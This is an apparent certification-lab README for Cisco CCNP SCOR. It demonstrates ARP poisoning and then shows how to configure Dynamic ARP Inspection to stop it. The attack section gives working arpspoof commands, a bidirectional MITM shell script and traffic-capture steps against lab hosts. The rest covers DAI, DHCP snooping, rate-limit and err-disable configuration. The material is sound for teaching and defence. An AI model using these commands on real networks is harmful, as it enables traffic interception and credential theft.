# CCNP SCOR 350-701 - LAN Security: Dynamic ARP Inspection (DAI)

[![CCNP SCOR](https://img.shields.io/badge/CCNP-SCOR%20350--701-blue)](https://www.cisco.com/c/en/us/training-events/training-certifications/exams/current-list/scor-350-701.html)
[![License](https://img.shields.io/badge/License-Educational-green.svg)](LICENSE)
[![Lab Status](https://img.shields.io/badge/Lab-Verified-success.svg)](README.md)
[![Security](https://img.shields.io/badge/Topic-Layer%202%20Security-red.svg)](README.md)

> **Complete demonstration of ARP Poisoning attacks and Dynamic ARP Inspection (DAI) implementation for CCNP Security SCOR 350-701 certification**

---

## 📋 Table of Contents

- [Overview](#overview)
- [Lab Topology](#lab-topology)
- [Understanding ARP and Its Vulnerabilities](#understanding-arp-and-its-vulnerabilities)
- [ARP Poisoning Attack](#arp-poisoning-attack)
  - [Attack Theory](#attack-theory)
  - [Attack Demonstration](#attack-demonstration)
  - [Attack Commands and Execution](#attack-commands-and-execution)
- [Dynamic ARP Inspection (DAI)](#dynamic-arp-inspection-dai)
  - [How DAI Works](#how-dai-works)
  - [DAI Configuration](#dai-configuration)
  - [Verification and Testing](#verification-and-testing)
- [ARP Table Analysis](#arp-table-analysis)
- [Port Err-Disabled Protection](#port-err-disabled-protection)
- [Complete Configuration Guide](#complete-configuration-guide)
- [CCNP SCOR Exam Topics](#ccnp-scor-exam-topics)
- [Troubleshooting](#troubleshooting)
- [Lab Requirements](#lab-requirements)
- [Additional Resources](#additional-resources)

---

## 🔍 Overview

This repository provides a comprehensive hands-on lab for understanding **ARP Poisoning attacks** and implementing **Dynamic ARP Inspection (DAI)** as a defense mechanism. These are critical topics for the **Cisco CCNP Security SCOR 350-701** certification exam.

### What You'll Learn

✅ **ARP Protocol fundamentals** and security weaknesses  
✅ **ARP Poisoning (ARP Spoofing)** attack techniques  
✅ **Man-in-the-Middle (MITM)** attacks using arpspoof  
✅ **Dynamic ARP Inspection (DAI)** configuration and implementation  
✅ **Integration with DHCP Snooping** for binding database  
✅ **ARP rate limiting** and err-disabled recovery  
✅ **ARP ACLs** for static IP environments  
✅ **Real-world Layer 2 security** best practices  

### Attack and Defense Summary

| Component | Description | Impact |
|-----------|-------------|--------|
| **Attack Vector** | ARP Poisoning using arpspoof | MITM, traffic interception, DoS |
| **Target** | Router (192.168.1.55) and PC (192.168.1.183) | Bidirectional traffic redirection |
| **Defense** | Dynamic ARP Inspection (DAI) | Validates ARP packets, drops spoofed traffic |
| **Protection** | Err-disabled on violation | Automatically disables attacking port |

---

## 🌐 Lab Topology

![Network Topology](topolgy.png)

### Topology Overview

```
                    ┌─────────────────────┐
                    │   Router/Gateway    │
                    │   192.168.1.55/24   │
                    │  (ARP Target #1)    │
                    └──────────┬──────────┘
                               │ Gi0/24 (Trusted)
                               │
                    ┌──────────┴──────────┐
                    │   Cisco Switch      │
                    │   192.168.1.1/24    │
                    │  (DAI Enabled)      │
                    └──────────┬──────────┘
                               │
           ┌───────────────────┼───────────────────┐
           │                   │                   │
      Fa0/1 (Untrusted)   Fa0/2 (Untrusted)  Fa0/10 (Untrusted)
           │                   │                   │
    ┌──────┴──────┐    ┌───────┴────────┐   ┌─────┴──────┐
    │  Attacker   │    │  Victim PC     │   │   Client   │
    │ Kali Linux  │    │ 192.168.1.183  │   │  Devices   │
    │ (arpspoof)  │    │ (ARP Target #2)│   │            │
    └─────────────┘    └────────────────┘   └────────────┘
```

### Network Details

| Device | Role | IP Address | MAC Address | Interface | Trust Status |
|--------|------|------------|-------------|-----------|--------------|
| **Router** | Gateway/Target 1 | 192.168.1.55/24 | 00:0C:29:XX:XX:55 | Gi0/24 | TRUSTED |
| **Switch** | Layer 2 Security | 192.168.1.1/24 | N/A | Management | N/A |
| **Victim PC** | End Host/Target 2 | 192.168.1.183/24 | 00:0C:29:XX:XX:83 | Fa0/2 | UNTRUSTED |
| **Attacker** | Kali Linux | DHCP | Variable | Fa0/1 | UNTRUSTED |
| **Clients** | End Users | DHCP | Various | Fa0/3-22 | UNTRUSTED |

### VLAN Configuration

- **VLAN 1** - Default (Management and all devices for this lab)
- **VLAN 10** - User Data (optional segregation)
- **VLAN 99** - Management (best practice)

---

## 📡 Understanding ARP and Its Vulnerabilities

### What is ARP (Address Resolution Protocol)?

**ARP** is a Layer 2 protocol used to map IP addresses (Layer 3) to MAC addresses (Layer 2) within a local network segment.

#### ARP Operation Flow

```
┌──────────────────────────────────────────────────────────────┐
│                    Normal ARP Process                        │
└──────────────────────────────────────────────────────────────┘

Step 1: PC needs to communicate with Router (192.168.1.55)
        
PC (192.168.1.183)
    │
    ├─► ARP Request (Broadcast)
    │   "Who has 192.168.1.55? Tell 192.168.1.183"
    │   Src MAC: 00:0C:29:XX:XX:83
    │   Dst MAC: FF:FF:FF:FF:FF:FF (Broadcast)
    │
    └──────────────────────────────► All devices receive
    
Step 2: Router responds

Router (192.168.1.55)
    │
    ├─► ARP Reply (Unicast)
    │   "192.168.1.55 is at 00:0C:29:XX:XX:55"
    │   Src MAC: 00:0C:29:XX:XX:55
    │   Dst MAC: 00:0C:29:XX:XX:83
    │
    └──────────────────────────────► PC receives and caches

Step 3: ARP Table Updated

PC's ARP Table:
┌──────────────────┬────────────────────┐
│   IP Address     │    MAC Address     │
├──────────────────┼────────────────────┤
│ 192.168.1.55     │ 00:0C:29:XX:XX:55  │
└──────────────────┴────────────────────┘
```

### ARP Vulnerabilities

ARP has **NO built-in security mechanisms**:

❌ **No Authentication** - Any device can send ARP replies  
❌ **No Encryption** - ARP packets sent in plaintext  
❌ **No Validation** - Devices accept all ARP replies  
❌ **Stateless Protocol** - Unsolicited ARP replies accepted  
❌ **Broadcast Nature** - Easy to intercept and manipulate  

### Security Implications

| Vulnerability | Exploitation Method | Impact |
|---------------|---------------------|--------|
| **Unsolicited ARP Replies** | Send fake ARP without request | Cache poisoning |
| **ARP Reply Spoofing** | Respond to requests with fake MAC | Traffic redirection |
| **Gratuitous ARP Abuse** | Announce fake IP-to-MAC mapping | Network-wide poisoning |
| **ARP Flooding** | Send massive ARP packets | DoS, CAM table overflow |

---

## ⚠️ ARP Poisoning Attack

![ARP Poisoning Attack](ARP_Poisioning.png)

### Attack Theory

**ARP Poisoning (ARP Spoofing)** is a Man-in-the-Middle (MITM) attack where an attacker sends falsified ARP messages to associate their MAC address with the IP address of another host (typically the default gateway). This causes traffic intended for that IP to be sent to the attacker instead.

### Attack Mechanism

```
┌────────────────────────────────────────────────────────────────┐
│              ARP Poisoning Attack Flow                         │
└────────────────────────────────────────────────────────────────┘

BEFORE ATTACK:
──────────────
PC (192.168.1.183) ──────► Router (192.168.1.55) ──────► Internet
   ARP: 192.168.1.55 = 00:0C:29:XX:XX:55 (Legitimate)


DURING ATTACK:
──────────────
Attacker sends poisoned ARP to PC:
┌──────────────────────────────────────────────────┐
│ "192.168.1.55 is at AA:BB:CC:DD:EE:FF"          │
│  (Attacker's MAC)                                │
└──────────────────────────────────────────────────┘

PC's ARP Table (POISONED):
┌──────────────────┬────────────────────┐
│   IP Address     │    MAC Address     │
├──────────────────┼────────────────────┤
│ 192.168.1.55     │ AA:BB:CC:DD:EE:FF  │ ← Attacker's MAC!
└──────────────────┴────────────────────┘


Attacker sends poisoned ARP to Router:
┌──────────────────────────────────────────────────┐
│ "192.168.1.183 is at AA:BB:CC:DD:EE:FF"         │
│  (Attacker's MAC)                                │
└──────────────────────────────────────────────────┘

Router's ARP Table (POISONED):
┌──────────────────┬────────────────────┐
│   IP Address     │    MAC Address     │
├──────────────────┼────────────────────┤
│ 192.168.1.183    │ AA:BB:CC:DD:EE:FF  │ ← Attacker's MAC!
└──────────────────┴────────────────────┘


AFTER ATTACK (MITM Established):
─────────────────────────────────

PC (192.168.1.183) 
    │
    ├──► Thinks Router is at AA:BB:CC:DD:EE:FF
    │
    └────────► Attacker (AA:BB:CC:DD:EE:FF)
                    │
                    ├──► Intercepts traffic
                    ├──► Logs credentials
                    ├──► Modifies packets
                    │
                    └────────► Router (192.168.1.55)
                                    │
                                    └──► Internet
```

### Attack Types

| Attack Type | Description | Use Case |
|-------------|-------------|----------|
| **Bidirectional Poisoning** | Poison both victim and gateway | Full MITM, intercept all traffic |
| **Unidirectional Poisoning** | Poison only victim | Monitor outbound traffic |
| **Gateway Poisoning** | Poison entire subnet's gateway | Network-wide MITM |
| **Targeted Poisoning** | Poison specific host-to-host | Selective traffic interception |

---

## 🎯 Attack Demonstration

### Host Discovery

![Host List](Host_List.png)

Before launching the attack, the attacker performs network reconnaissance to identify targets:

```bash
# Step 1: Discover active hosts on the network
sudo nmap -sn 192.168.1.0/24

# Output example:
# Nmap scan report for 192.168.1.55
# Host is up (0.0010s latency).
# MAC Address: 00:0C:29:XX:XX:55 (VMware)
#
# Nmap scan report for 192.168.1.183
# Host is up (0.0012s latency).
# MAC Address: 00:0C:29:XX:XX:83 (VMware)

# Step 2: Identify the gateway
ip route | grep default
# default via 192.168.1.55 dev eth0

# Step 3: Check current ARP table
arp -a
# ? (192.168.1.55) at 00:0c:29:xx:xx:55 [ether] on eth0
# ? (192.168.1.183) at 00:0c:29:xx:xx:83 [ether] on eth0
```

**Identified Targets:**
- **Target 1 (Gateway):** 192.168.1.55 - Router
- **Target 2 (Victim PC):** 192.168.1.183 - Windows/Linux Client

---

### Attack Commands and Execution

#### Attack Setup

```bash
# Step 1: Enable IP forwarding (critical for MITM)
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward

# Verify
cat /proc/sys/net/ipv4/ip_forward
# Output: 1

# Step 2: Install arpspoof (if not already installed)
sudo apt update
sudo apt install dsniff -y

# Verify installation
which arpspoof
# Output: /usr/sbin/arpspoof
```

---

#### **Attack Command 1: Poison Victim PC → Router**

```bash
# This command tells the Victim PC that the Router is at the attacker's MAC
sudo arpspoof -i eth0 -t 192.168.1.183 192.168.1.55
```

**Command Breakdown:**

| Parameter | Value | Meaning |
|-----------|-------|---------|
| `-i eth0` | eth0 | Network interface to use |
| `-t 192.168.1.183` | Target (Victim PC) | Device whose ARP cache to poison |
| `192.168.1.55` | Host (Router) | IP address to impersonate |

**What Happens:**
```
Attacker continuously sends to Victim PC:
┌────────────────────────────────────────────────────────┐
│ ARP Reply:                                             │
│ "192.168.1.55 is at AA:BB:CC:DD:EE:FF"                │
│  (AA:BB:CC:DD:EE:FF = Attacker's MAC)                 │
└────────────────────────────────────────────────────────┘

Victim PC's ARP Table becomes:
192.168.1.55 → AA:BB:CC:DD:EE:FF (Attacker's MAC)

Result: All traffic to Router goes to Attacker
```

**Expected Terminal Output:**
```bash
sudo arpspoof -i eth0 -t 192.168.1.183 192.168.1.55

# Output:
0:c:29:xx:xx:ff aa:bb:cc:dd:ee:ff 0806 42: arp reply 192.168.1.55 is-at aa:bb:cc:dd:ee:ff
0:c:29:xx:xx:ff aa:bb:cc:dd:ee:ff 0806 42: arp reply 192.168.1.55 is-at aa:bb:cc:dd:ee:ff
0:c:29:xx:xx:ff aa:bb:cc:dd:ee:ff 0806 42: arp reply 192.168.1.55 is-at aa:bb:cc:dd:ee:ff
(repeats continuously...)
```

---

#### **Attack Command 2: Poison Router → Victim PC**

```bash
# This command tells the Router that the Victim PC is at the attacker's MAC
sudo arpspoof -i eth0 -t 192.168.1.55 192.168.1.183
```

**Command Breakdown:**

| Parameter | Value | Meaning |
|-----------|-------|---------|
| `-i eth0` | eth0 | Network interface to use |
| `-t 192.168.1.55` | Target (Router) | Device whose ARP cache to poison |
| `192.168.1.183` | Host (Victim PC) | IP address to impersonate |

**What Happens:**
```
Attacker continuously sends to Router:
┌────────────────────────────────────────────────────────┐
│ ARP Reply:                                             │
│ "192.168.1.183 is at AA:BB:CC:DD:EE:FF"               │
│  (AA:BB:CC:DD:EE:FF = Attacker's MAC)                 │
└────────────────────────────────────────────────────────┘

Router's ARP Table becomes:
192.168.1.183 → AA:BB:CC:DD:EE:FF (Attacker's MAC)

Result: All traffic to Victim PC goes to Attacker
```

**Expected Terminal Output:**
```bash
sudo arpspoof -i eth0 -t 192.168.1.55 192.168.1.183

# Output:
0:c:29:xx:xx:ff aa:bb:cc:dd:ee:ff 0806 42: arp reply 192.168.1.183 is-at aa:bb:cc:dd:ee:ff
0:c:29:xx:xx:ff aa:bb:cc:dd:ee:ff 0806 42: arp reply 192.168.1.183 is-at aa:bb:cc:dd:ee:ff
0:c:29:xx:xx:ff aa:bb:cc:dd:ee:ff 0806 42: arp reply 192.168.1.183 is-at aa:bb:cc:dd:ee:ff
(repeats continuously...)
```

---

#### **Complete MITM Attack (Bidirectional)**

For a full Man-in-the-Middle attack, you need to run **BOTH commands simultaneously** in separate terminal windows:

**Terminal 1:**
```bash
# Poison Victim → Router
sudo arpspoof -i eth0 -t 192.168.1.183 192.168.1.55
```

**Terminal 2:**
```bash
# Poison Router → Victim
sudo arpspoof -i eth0 -t 192.168.1.55 192.168.1.183
```

**Alternative: Single Command with Shell Script**

```bash
# Create attack script
cat > arp_mitm.sh << 'EOF'
#!/bin/bash
echo "Starting bidirectional ARP poisoning..."
echo 1 > /proc/sys/net/ipv4/ip_forward
arpspoof -i eth0 -t 192.168.1.183 192.168.1.55 &
arpspoof -i eth0 -t 192.168.1.55 192.168.1.183 &
echo "MITM attack in progress. Press Ctrl+C to stop."
wait
EOF

# Make executable
chmod +x arp_mitm.sh

# Execute
sudo ./arp_mitm.sh
```

---

### Attack Impact and Observation

#### On the Victim PC

**Before Attack:**
```bash
# Check ARP table
arp -a

# Output (Normal):
? (192.168.1.55) at 00:0c:29:xx:xx:55 [ether] on eth0
```

**During Attack:**
```bash
# Check ARP table
arp -a

# Output (POISONED):
? (192.168.1.55) at aa:bb:cc:dd:ee:ff [ether] on eth0
                     ↑
              Attacker's MAC!
```

![PC ARP Table Poisoned](PC_ARP_Table.png)

---

#### On the Router

**Before Attack:**
```cisco
Router# show arp

Protocol  Address         Age (min)  Hardware Addr   Type   Interface
Internet  192.168.1.183          5   000c.29xx.xx83  ARPA   GigabitEthernet0/0
```

**During Attack:**
```cisco
Router# show arp

Protocol  Address         Age (min)  Hardware Addr   Type   Interface
Internet  192.168.1.183          0   aabb.ccdd.eeff  ARPA   GigabitEthernet0/0
                                      ↑
                               Attacker's MAC!
```

![Router ARP Table Poisoned](Router_ARP_Table.png)

---

### Capturing Intercepted Traffic

While the attack is running, the attacker can capture all traffic:

```bash
# Terminal 3: Capture traffic with tcpdump
sudo tcpdump -i eth0 -w mitm_capture.pcap

# Terminal 4: Monitor HTTP traffic
sudo tcpdump -i eth0 -A 'tcp port 80'

# Terminal 5: Use Wireshark
sudo wireshark &
# Filter: ip.addr == 192.168.1.183
```

**What the attacker can see:**
- ✅ Unencrypted web traffic (HTTP)
- ✅ FTP credentials
- ✅ Telnet sessions
- ✅ Email (POP3, IMAP, SMTP without TLS)
- ✅ DNS queries
- ⚠️ HTTPS (encrypted but metadata visible)

---

### Stopping the Attack

```bash
# Press Ctrl+C in both terminal windows running arpspoof

# Clean up
sudo pkill arpspoof

# Restore IP forwarding
echo 0 | sudo tee /proc/sys/net/ipv4/ip_forward

# Victim needs to clear ARP cache:
# Windows:
arp -d

# Linux:
sudo ip -s -s neigh flush all
```

---

## 🛡️ Dynamic ARP Inspection (DAI)

### How DAI Works

**Dynamic ARP Inspection (DAI)** is a security feature that validates ARP packets against a trusted database before allowing them to be forwarded. It prevents ARP poisoning attacks by:

1. **Intercepting all ARP packets** on untrusted ports
2. **Validating** against DHCP snooping binding table or ARP ACL
3. **Dropping** invalid or spoofed ARP packets
4. **Logging** security violations
5. **Err-disabling** ports that exceed rate limits

### DAI Architecture

```
┌─────────────────────────────────────────────────────────────┐
│              DAI Validation Process                         │
└─────────────────────────────────────────────────────────────┘

ARP Packet arrives on Fa0/1 (Untrusted Port)
            │
            ├──► Is port TRUSTED?
            │         │
            │         ├─► YES → Forward packet (no inspection)
            │         │
            │         └─► NO → Continue to validation
            │
            ├──► Check DHCP Snooping Binding Table
            │         │
            │         ├─► Match found?
            │         │      │
            │         │      ├─► YES → Validate IP-MAC-VLAN-Port
            │         │      │         │
            │         │      │         ├─► Valid → Forward
            │         │      │         │
            │         │      │         └─► Invalid → DROP + LOG
            │         │      │
            │         │      └─► NO → Check ARP ACL
            │         │               │
            │         │               ├─► Match → Forward
            │         │               │
            │         │               └─► No match → DROP + LOG
            │
            └──► Additional Validations (if enabled):
                      │
                      ├─► Source MAC validation
                      ├─► Destination MAC validation  
                      ├─► IP address validation
                      └─► Rate limiting check
                              │
                              ├─► Within limit → Forward
                              │
                              └─► Exceeded → Err-disable port
```

### DAI Trust Model

| Port Type | Trust Status | Behavior |
|-----------|-------------|----------|
| **Uplinks to routers** | TRUSTED | All ARP packets allowed, no inspection |
| **Trunk ports** | TRUSTED | All ARP packets allowed |
| **Ports to DHCP servers** | TRUSTED | All ARP packets allowed |
| **Access ports (end users)** | UNTRUSTED | All ARP packets inspected and validated |

---

## 🔧 DAI Configuration

### Prerequisites

Before configuring DAI, ensure:

```cisco
! 1. DHCP Snooping must be enabled (DAI depends on it)
Switch# show ip dhcp snooping

! If not enabled:
Switch(config)# ip dhcp snooping
Switch(config)# ip dhcp snooping vlan 1,10,20

! 2. Configure trusted ports for DHCP
Switch(config)# interface gigabitethernet 0/24
Switch(config-if)# ip dhcp snooping trust
```

---

### Step-by-Step DAI Configuration

#### **Step 1: Enable DAI on VLANs**

```cisco
! Enter global configuration
Switch# configure terminal

! Enable DAI on VLAN 1 (adjust based on your topology)
Switch(config)# ip arp inspection vlan 1

! Enable on multiple VLANs
Switch(config)# ip arp inspection vlan 1,10,20,30

! Enable on VLAN range
Switch(config)# ip arp inspection vlan 1-50

! Verify
Switch(config)# do show ip arp inspection vlan 1
```

**Expected Output:**
```
Source Mac Validation      : Disabled
Destination Mac Validation : Disabled
IP Address Validation      : Disabled

 Vlan     Configuration    Operation   ACL Match          Static ACL
 ----     -------------    ---------   ---------          ----------
    1     Enabled          Active

 Vlan     ACL Logging      DHCP Logging      Probe Logging
 ----     -----------      ------------      -------------
    1     Deny             Deny              Off
```

---

#### **Step 2: Configure Trusted Ports**

**CRITICAL:** Trust ports connected to legitimate devices (routers, switches, DHCP servers).

```cisco
! Trust port to router/gateway
Switch(config)# interface gigabitethernet 0/24
Switch(config-if)# description "Router - TRUSTED for DAI"
Switch(config-if)# ip arp inspection trust
Switch(config-if)# exit

! Trust trunk ports
Switch(config)# interface range gigabitethernet 0/23-24
Switch(config-if-range)# ip arp inspection trust
Switch(config-if-range)# exit

! Verify trusted ports
Switch(config)# do show ip arp inspection interfaces
```

**Expected Output:**
```
Interface        Trust State     Rate (pps)    Burst Interval
 ---------------  -----------     ----------    --------------
 Gi0/24           Trusted                None              N/A
 Fa0/1            Untrusted                15                1
 Fa0/2            Untrusted                15                1
```

---

#### **Step 3: Configure ARP Rate Limiting (CRITICAL)**

Rate limiting prevents ARP flooding attacks and protects against err-disabled conditions.

```cisco
! Set rate limit on untrusted ports (default is 15 pps)
Switch(config)# interface range fastethernet 0/1-22
Switch(config-if-range)# ip arp inspection limit rate 15
Switch(config-if-range)# exit

! Lower rate for single workstations (recommended)
Switch(config)# interface range fastethernet 0/1-10
Switch(config-if-range)# ip arp inspection limit rate 10
Switch(config-if-range)# exit

! Higher rate for access points or servers
Switch(config)# interface fastethernet 0/20
Switch(config-if-range)# ip arp inspection limit rate 30
Switch(config-if-range)# exit

! Disable burst interval (optional - more strict)
Switch(config)# interface range fastethernet 0/1-22
Switch(config-if-range)# ip arp inspection limit rate 10 burst interval 1
Switch(config-if-range)# exit
```

**Rate Limit Recommendations:**

| Device Type | Recommended Rate (pps) | Burst Interval |
|-------------|------------------------|----------------|
| Desktop PC | 10-15 | 1 second |
| Laptop | 10-15 | 1 second |
| Wireless AP | 25-50 | 1 second |
| VoIP Phone | 10-15 | 1 second |
| Server | 30-50 | 1 second |
| Trusted Ports | None | N/A |

---

#### **Step 4: Enable Additional Validations (Recommended)**

```cisco
! Validate source MAC address
! Checks if source MAC in Ethernet header matches sender MAC in ARP body
Switch(config)# ip arp inspection validate src-mac

! Validate destination MAC address
! Checks if destination MAC in Ethernet header matches target MAC in ARP body
Switch(config)# ip arp inspection validate dst-mac

! Validate IP addresses
! Checks for invalid/unexpected IP addresses (0.0.0.0, 255.255.255.255, multicast)
Switch(config)# ip arp inspection validate ip

! Enable ALL validations at once (RECOMMENDED)
Switch(config)# ip arp inspection validate src-mac dst-mac ip

! Verify
Switch(config)# do show ip arp inspection
```

**Validation Explanations:**

| Validation Type | What It Checks | Prevents |
|-----------------|----------------|----------|
| `src-mac` | Sender MAC in ARP = Source MAC in Ethernet frame | MAC spoofing in ARP payload |
| `dst-mac` | Target MAC in ARP = Destination MAC in Ethernet frame | ARP reply spoofing |
| `ip` | Valid IP addresses (not 0.0.0.0, broadcast, multicast) | Invalid IP attacks |

---

#### **Step 5: Configure Logging**

```cisco
! Log dropped packets to buffer
Switch(config)# ip arp inspection log-buffer entries 1024

! Log dropped ARP packets
Switch(config)# ip arp inspection vlan 1 logging dhcp-bindings

! View logs
Switch# show ip arp inspection log

! Send logs to syslog server
Switch(config)# logging host 192.168.1.100
Switch(config)# logging trap informational
```

---

#### **Step 6: Configure ARP ACL (for Static IP Environments)**

If you have devices with static IPs (not using DHCP), create an ARP ACL:

```cisco
! Create ARP ACL
Switch(config)# arp access-list STATIC-HOSTS

! Permit specific IP-to-MAC bindings
Switch(config-arp-nacl)# permit ip host 192.168.1.55 mac host 000c.29xx.xx55
Switch(config-arp-nacl)# permit ip host 192.168.1.100 mac host 000c.29xx.xx01
Switch(config-arp-nacl)# exit

! Apply ARP ACL to VLAN
Switch(config)# ip arp inspection filter STATIC-HOSTS vlan 1

! Verify
Switch# show ip arp inspection
```

**Important:** If using ARP ACL, decide on the action for non-matching entries:

```cisco
! Allow non-matching entries (check DHCP snooping table)
Switch(config)# ip arp inspection filter STATIC-HOSTS vlan 1

! Deny non-matching entries (strict mode - use with caution)
Switch(config)# ip arp inspection filter STATIC-HOSTS vlan 1 static
```

---

#### **Step 7: Configure Err-Disable Recovery**

```cisco
! Enable automatic recovery from DAI violations
Switch(config)# errdisable recovery cause arp-inspection

! Set recovery interval (default 300 seconds)
Switch(config)# errdisable recovery interval 180

! Verify
Switch# show errdisable recovery
```

---

### Complete DAI Configuration Example

```cisco
!
! ========== DYNAMIC ARP INSPECTION CONFIGURATION ==========
!
hostname SCOR-DAI-Switch
!
! Enable DHCP Snooping (prerequisite for DAI)
ip dhcp snooping
ip dhcp snooping vlan 1,10,20
no ip dhcp snooping information option
ip dhcp snooping database flash:dhcp_snooping.db
!
! Enable Dynamic ARP Inspection
ip arp inspection vlan 1,10,20
!
! Enable all validations
ip arp inspection validate src-mac dst-mac ip
!
! Configure logging
ip arp inspection log-buffer entries 1024
!
! ARP ACL for static hosts (optional)
arp access-list STATIC-HOSTS
 permit ip host 192.168.1.55 mac host 000c.29xx.xx55
 permit ip host 192.168.1.100 mac host 000c.29xx.xx01
!
! Apply ARP ACL
ip arp inspection filter STATIC-HOSTS vlan 1
!
! Err-disable recovery
errdisable recovery cause arp-inspection
errdisable recovery interval 180
!
! ========== INTERFACE CONFIGURATION ==========
!
! Trusted port to Router/Gateway
interface GigabitEthernet0/24
 description ** ROUTER - TRUSTED **
 switchport mode access
 ip dhcp snooping trust
 ip arp inspection trust
 no ip arp inspection limit
!
! Untrusted access ports (will be err-disabled on attack)
interface range FastEthernet0/1-22
 description ** END USERS - UNTRUSTED **
 switchport mode access
 switchport access vlan 1
 ip arp inspection limit rate 10 burst interval 1
 ip dhcp snooping limit rate 10
 spanning-tree portfast
 spanning-tree bpduguard enable
!
! Attacker port (for lab demonstration)
interface FastEthernet0/1
 description ** ATTACKER PORT - WILL BE ERR-DISABLED **
 switchport mode access
 switchport access vlan 1
 ip arp inspection limit rate 10 burst interval 1
!
! Victim PC port
interface FastEthernet0/2
 description ** VICTIM PC **
 switchport mode access
 switchport access vlan 1
 ip arp inspection limit rate 10 burst interval 1
!
end
!
copy running-config startup-config
!
```

---

## ✅ Verification and Testing

### Step 1: Verify DAI Global Status

```cisco
Switch# show ip arp inspection
```

**Expected Output:**
```
Source Mac Validation      : Enabled
Destination Mac Validation : Enabled
IP Address Validation      : Enabled

 Vlan     Configuration    Operation   ACL Match          Static ACL
 ----     -------------    ---------   ---------          ----------
    1     Enabled          Active      STATIC-HOSTS       No

 Vlan     ACL Logging      DHCP Logging      Probe Logging
 ----     -----------      ------------      -------------
    1     Acl-Match        Deny              Off
```

---

### Step 2: Check DAI Interface Status

```cisco
Switch# show ip arp inspection interfaces
```

**Expected Output:**
```
Interface        Trust State     Rate (pps)    Burst Interval
 ---------------  -----------     ----------    --------------
 Fa0/1            Untrusted              10                   1
 Fa0/2            Untrusted              10                   1
 Gi0/24           Trusted              None                 N/A

 Interface        Forwarded    Dropped     DHCP Drops      ACL Drops
 ---------------  ---------    -------     ----------      ---------
 Fa0/1                    0         15             15              0
 Fa0/2                   24          0              0              0
 Gi0/24                 156          0              0              0
```

---

### Step 3: View ARP Inspection Statistics

```cisco
Switch# show ip arp inspection statistics vlan 1
```

**Expected Output:**
```
 Vlan      Forwarded        Dropped     DHCP Drops      ACL Drops
 ----      ---------        -------     ----------      ---------
    1           1245            156            145             11

 Vlan   DHCP Permits    ACL Permits  Probe Permits   Source MAC Failures
 ----   ------------    -----------  -------------   -------------------
    1           1089            156              0                    45

 Vlan   Dest MAC Failures   IP Validation Failures   Invalid Protocol Data
 ----   -----------------   ----------------------   ---------------------
    1                  12                       15                      8
```

---

### Step 4: Check DAI Log Buffer

```cisco
Switch# show ip arp inspection log
```

**Sample Output:**
```
Total Log Buffer Size: 1024
Syslog rate: 0 entries per 10 seconds.

Interface   Vlan  Sender MAC      Sender IP       Num Pkts   Reason            Time
----------  ----  --------------  --------------  ---------  ----------------  ----
Fa0/1          1  aabb.ccdd.eeff  192.168.1.55           15  DHCP snooping     00:05:23
Fa0/1          1  aabb.ccdd.eeff  192.168.1.183          12  DHCP snooping     00:05:45
```

---

### Step 5: Monitor ARP Table

```cisco
Switch# show ip arp
Switch# show arp

Protocol  Address          Age (min)  Hardware Addr   Type   Interface
Internet  192.168.1.55            0   000c.29xx.xx55  ARPA   Vlan1
Internet  192.168.1.183           5   000c.29xx.xx83  ARPA   Vlan1
```

---

## 🚨 Port Err-Disabled Protection

### What Triggers Err-Disabled?

When DAI is configured with rate limiting, ports that exceed the ARP packet rate limit will be automatically **shut down (err-disabled)** to protect the network.

### Attack Triggering Err-Disabled

When the attacker runs arpspoof:

```bash
# Attacker executes both commands
sudo arpspoof -i eth0 -t 192.168.1.183 192.168.1.55
sudo arpspoof -i eth0 -t 192.168.1.55 192.168.1.183
```

**What happens on the switch:**

```cisco
! Real-time monitoring
Switch# show logging

%IP_ARP_INSPECTION-4-RATE_LIMIT_EXCEEDED: Rate limit exceeded on Fa0/1
%PM-4-ERR_DISABLE: arp-inspection error detected on Fa0/1, putting Fa0/1 in err-disable state

! Port status changes
Switch# show interfaces status

Port      Name               Status       Reason               Err-disabled Vlans
Fa0/1     Attacker Port      err-disabled arp-inspection
```

### Verification After Attack

```cisco
! Check err-disabled ports
Switch# show interfaces status err-disabled

Port      Name               Status       Reason               Err-disabled Vlans
Fa0/1     Attacker Port      err-disabled arp-inspection

! View detailed error
Switch# show errdisable detect

ErrDisable Reason            Timer Status
-----------------            --------------
arp-inspection               Enabled

Timer interval: 180 seconds

Interfaces that will be enabled at the next timeout:
Interface    Errdisable reason    Time left(sec)
---------    -----------------    --------------
Fa0/1        arp-inspection              145
```

---

### Manual Port Recovery

```cisco
! Method 1: Shutdown and no shutdown
Switch# configure terminal
Switch(config)# interface fastethernet 0/1
Switch(config-if)# shutdown
Switch(config-if)# no shutdown
Switch(config-if)# exit
Switch# show interfaces fastethernet 0/1 status

! Port should now be up
```

```cisco
! Method 2: Clear err-disable (doesn't always work)
Switch# clear errdisable interface fastethernet 0/1
```

---

### Automatic Recovery Configuration

```cisco
! Enable automatic recovery
Switch(config)# errdisable recovery cause arp-inspection

! Set recovery time (180 seconds = 3 minutes)
Switch(config)# errdisable recovery interval 180

! Verify
Switch# show errdisable recovery

ErrDisable Reason            Timer Status
-----------------            --------------
arp-inspection               Enabled

Timer interval: 180 seconds

Interfaces that will be enabled at the next timeout:
Interface    Errdisable reason    Time left(sec)
---------    -----------------    --------------
Fa0/1        arp-inspection              120
```

---

### Preventing Err-Disabled (Adjust Rate Limits)

If legitimate devices are being err-disabled (false positives):

```cisco
! Increase rate limit on affected ports
Switch(config)# interface fastethernet 0/5
Switch(config-if)# ip arp inspection limit rate 25 burst interval 2
Switch(config-if)# exit

! Or disable rate limiting (not recommended for untrusted ports)
Switch(config)# interface fastethernet 0/5
Switch(config-if)# no ip arp inspection limit
```

---

## 📊 ARP Table Analysis

### Legitimate ARP Tables (Before Attack)

#### PC ARP Table (Normal)

![PC ARP Table - Normal](PC_ARP_Table.png)

```bash
# Windows
C:\> arp -a

Interface: 192.168.1.183 --- 0xb
  Internet Address      Physical Address      Type
  192.168.1.1          00-0c-29-xx-xx-01     dynamic
  192.168.1.55         00-0c-29-xx-xx-55     dynamic   ← Correct Gateway MAC
  192.168.1.255        ff-ff-ff-ff-ff-ff     static

# Linux
$ arp -n

Address                  HWtype  HWaddress           Flags Mask            Iface
192.168.1.55            ether   00:0c:29:xx:xx:55   C                     eth0  ← Correct
192.168.1.1             ether   00:0c:29:xx:xx:01   C                     eth0
```

---

#### Router ARP Table (Normal)

![Router ARP Table - Normal](Router_ARP_Table.png)

```cisco
Router# show ip arp

Protocol  Address          Age (min)  Hardware Addr   Type   Interface
Internet  192.168.1.1            -   000c.29xx.xx01  ARPA   GigabitEthernet0/0
